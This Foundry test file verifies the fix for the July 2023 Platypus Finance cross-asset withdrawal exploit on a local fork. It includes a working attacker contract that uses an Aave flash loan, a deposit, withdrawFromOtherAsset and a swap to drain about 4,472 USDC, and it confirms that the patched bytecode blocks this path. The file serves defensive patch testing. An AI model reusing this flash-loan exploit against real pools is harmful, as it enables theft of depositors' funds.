// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Platypus Finance cross-asset withdrawal exploit (July 2023).
//
// The fix (patch/fix.diff) is the one Platypus shipped in the Pool implementation it
// upgraded to right after the attack (0x6513ad23…): withdrawFromOtherAsset() converts the
// wanted-asset `liquidity` into initial-asset LP with the new convertLp(), which scales by
// each asset's liability per LP share, instead of only rescaling decimals 1:1.
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain contract's exact settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode (byte-identical to the deployed 0x6513ad23… runtime). The Pool proxy 0xbe5254…
// delegatecalls into the implementation 0x7e1333… at the fork block.
//
// Run offline: _shared/run_poc.sh 2023-07-Platypus02_exp --match-path test/Platypus02_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IAssetLike is IERC20Like {
    function cash() external view returns (uint256);
    function liability() external view returns (uint256);
}

interface IAaveFlashloanSimple {
    function flashLoanSimple(
        address receiverAddress,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface IPlatypusPool {
    function deposit(address token, uint256 amount, address to, uint256 deadline) external returns (uint256);
    function withdraw(address token, uint256 liquidity, uint256 minimumAmount, address to, uint256 deadline)
        external
        returns (uint256);
    function withdrawFromOtherAsset(
        address initialToken,
        address wantedToken,
        uint256 liquidity,
        uint256 minimumAmount,
        address to,
        uint256 deadline
    ) external returns (uint256);
    function swap(
        address fromToken,
        address toToken,
        uint256 fromAmount,
        uint256 minimumToAmount,
        address to,
        uint256 deadline
    ) external returns (uint256, uint256);
}

interface IPatchedPool {
    function convertLp(address lp1, address lp2, uint256 amountLp1) external view returns (uint256);
}

IERC20Like constant USDC = IERC20Like(0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E);
IERC20Like constant USDT_E = IERC20Like(0xc7198437980c041c805A1EDcbA50c1Ce5db95118);
IAssetLike constant LP_USDC = IAssetLike(0x06f01502327De1c37076Bea4689a7e44279155e9);
IAssetLike constant LP_USDT_E = IAssetLike(0xDEA7bf752Ef25301DbB2e9288338A1a9013EC194);
IPlatypusPool constant POOL = IPlatypusPool(0xbe52548488992Cc76fFA1B42f3A58F646864df45);
address constant POOL_IMPL = 0x7e1333a39aBeD9A5664661957B80ba01D2702B1E;
IAaveFlashloanSimple constant AAVE_V3 = IAaveFlashloanSimple(0x794a61358D6845594F94dc1DB02A252b5b4814aD);

/// The DeFiHackLabs attack from test/Platypus02_exp.sol (testExploit + executeOperation),
/// moved into its own contract so it can run against both versions.
contract Platypus02Attacker {
    function run() external {
        AAVE_V3.flashLoanSimple(address(this), address(USDC), 85_000 * 1e6, new bytes(0), 0);
    }

    function executeOperation(address, uint256 amount, uint256 premium, address, bytes calldata)
        external
        returns (bool)
    {
        USDC.approve(address(AAVE_V3), amount + premium);

        USDC.approve(address(POOL), USDC.balanceOf(address(this)));
        POOL.deposit(address(USDC), USDC.balanceOf(address(this)), address(this), block.timestamp);

        LP_USDC.approve(address(POOL), LP_USDC.balanceOf(address(this)));
        POOL.withdrawFromOtherAsset(
            address(USDC), address(USDT_E), LP_USDC.balanceOf(address(this)), 0, address(this), block.timestamp
        );

        USDT_E.approve(address(POOL), USDT_E.balanceOf(address(this)));
        POOL.swap(address(USDT_E), address(USDC), USDT_E.balanceOf(address(this)), 0, address(this), block.timestamp);
        return true;
    }
}

contract Platypus02PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7e1333a39abed9a5664661957b80ba01d2702b1e.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 32_470_736);
        vm.label(address(USDC), "USDC");
        vm.label(address(USDT_E), "USDT.e");
        vm.label(address(LP_USDC), "LP_USDC");
        vm.label(address(LP_USDT_E), "LP_USDT.e");
        vm.label(address(POOL), "PlatypusPool");
        vm.label(POOL_IMPL, "PoolImpl");
        vm.label(address(AAVE_V3), "AaveV3");
    }

    function _applyPatch() internal {
        vm.etch(POOL_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original implementation the attack ends with ~4,472 USDC of profit,
    /// paid out of the USDT.e asset's cash.
    function test_vulnerable_crossAssetWithdrawOverpays() public {
        uint256 cashBefore = LP_USDC.cash() + LP_USDT_E.cash();
        Platypus02Attacker attacker = new Platypus02Attacker();
        attacker.run();
        uint256 profit = USDC.balanceOf(address(attacker));
        uint256 cashAfter = LP_USDC.cash() + LP_USDT_E.cash();
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", profit, 6);
        emit log_named_decimal_uint("vulnerable: USDC + USDT.e asset cash lost", cashBefore - cashAfter, 6);
        assertGt(profit, 4_000 * 1e6, "the original Pool pays the attacker > 4,000 USDC");
        assertGt(cashBefore - cashAfter, profit, "the profit comes out of the Pool's cash");
    }

    /// The same attack against the patched Pool.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 usdcCashBefore = LP_USDC.cash();
        uint256 usdteCashBefore = LP_USDT_E.cash();
        uint256 usdcLiabBefore = LP_USDC.liability();
        uint256 usdteLiabBefore = LP_USDT_E.liability();

        Platypus02Attacker attacker = new Platypus02Attacker();
        // The deposit mints 91,673.87 LP_USDC. The attack asks for 91,673.87 USDT.e-LP worth of
        // USDT.e; valued by liability per share, that now costs 96,748.07 LP_USDC, more than
        // the attacker holds, so pulling the LP reverts and the flash loan unwinds.
        vm.expectRevert("ERC20: transfer amount exceeds balance");
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker keeps nothing");
        assertEq(LP_USDC.cash(), usdcCashBefore, "USDC asset cash unchanged");
        assertEq(LP_USDT_E.cash(), usdteCashBefore, "USDT.e asset cash unchanged");
        assertEq(LP_USDC.liability(), usdcLiabBefore, "USDC asset liability unchanged");
        assertEq(LP_USDT_E.liability(), usdteLiabBefore, "USDT.e asset liability unchanged");
    }

    function _depositUsdc(address user, uint256 amount) internal returns (uint256 lp) {
        deal(address(USDC), user, amount);
        vm.startPrank(user);
        USDC.approve(address(POOL), amount);
        lp = POOL.deposit(address(USDC), amount, user, block.timestamp);
        vm.stopPrank();
    }

    /// Cross-asset withdrawal still works for an honest LP: a USDC depositor redeems all of
    /// its LP_USDC against the USDT.e asset at its liability value, with no profit.
    function test_patched_withdrawFromOtherAssetAtLpValue() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 deposited = 10_000 * 1e6;
        uint256 lp = _depositUsdc(alice, deposited);
        // LP_USDC liability carried by alice's LP: what the patched Pool burns from the USDC asset.
        uint256 usdcLiabilityOfLp = (LP_USDC.liability() * lp) / LP_USDC.totalSupply();
        // Express alice's LP_USDC in USDT.e-LP units (the `liquidity` argument is in wanted-asset LP).
        uint256 wantedLiquidity = IPatchedPool(address(POOL)).convertLp(address(LP_USDC), address(LP_USDT_E), lp);
        uint256 usdcLiabilityBefore = LP_USDC.liability();

        vm.startPrank(alice);
        LP_USDC.approve(address(POOL), lp);
        uint256 got = POOL.withdrawFromOtherAsset(
            address(USDC), address(USDT_E), wantedLiquidity, 0, alice, block.timestamp
        );
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice deposited USDC", deposited, 6);
        emit log_named_decimal_uint("patched: alice LP_USDC minted", lp, 6);
        emit log_named_decimal_uint("patched: USDT.e-LP liquidity requested", wantedLiquidity, 6);
        emit log_named_decimal_uint("patched: alice USDT.e received", got, 6);
        assertEq(USDT_E.balanceOf(alice), got, "USDT.e paid out");
        assertGt(got, (deposited * 98) / 100, "honest LP gets its value back");
        assertLe(got, deposited, "no profit from entering via USDC and leaving via USDT.e");
        // At most 1 LP unit of rounding dust can remain.
        assertLe(LP_USDC.balanceOf(alice), 1, "alice's LP_USDC is burnt");
        assertApproxEqAbs(
            usdcLiabilityBefore - LP_USDC.liability(), usdcLiabilityOfLp, 2, "USDC liability removed = LP's value"
        );
    }

    /// Same-asset deposit and withdraw are unchanged by the patch.
    function test_patched_depositAndWithdrawSameAsset() public {
        _applyPatch();
        address bob = makeAddr("bob");
        uint256 deposited = 10_000 * 1e6;
        uint256 lp = _depositUsdc(bob, deposited);

        vm.startPrank(bob);
        LP_USDC.approve(address(POOL), lp);
        uint256 got = POOL.withdraw(address(USDC), lp, 0, bob, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: bob USDC back", got, 6);
        assertEq(USDC.balanceOf(bob), got, "USDC paid out");
        assertEq(LP_USDC.balanceOf(bob), 0, "LP burnt");
        assertGt(got, (deposited * 98) / 100, "bob gets his deposit back, minus fees");
        assertLe(got, deposited, "no profit");
    }
}
